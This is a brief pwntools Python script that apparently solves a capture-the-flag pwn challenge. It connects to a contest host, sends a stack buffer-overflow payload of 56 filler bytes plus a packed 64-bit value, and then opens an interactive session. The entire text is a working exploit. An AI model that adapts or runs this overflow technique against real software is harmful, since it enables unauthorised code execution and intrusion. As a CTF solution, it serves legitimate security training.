from pwn import *

# Connect to the instance
conn = remote('chal.fallctf.com', 6002)
# Use process() for local challenge files.
# conn = process('./challenge')

# Receive the prompt
conn.recvuntil(b'> ')
# Send the payload
conn.sendline(b'A'*56 + p64(0xfedcba0987654321))

conn.interactive()
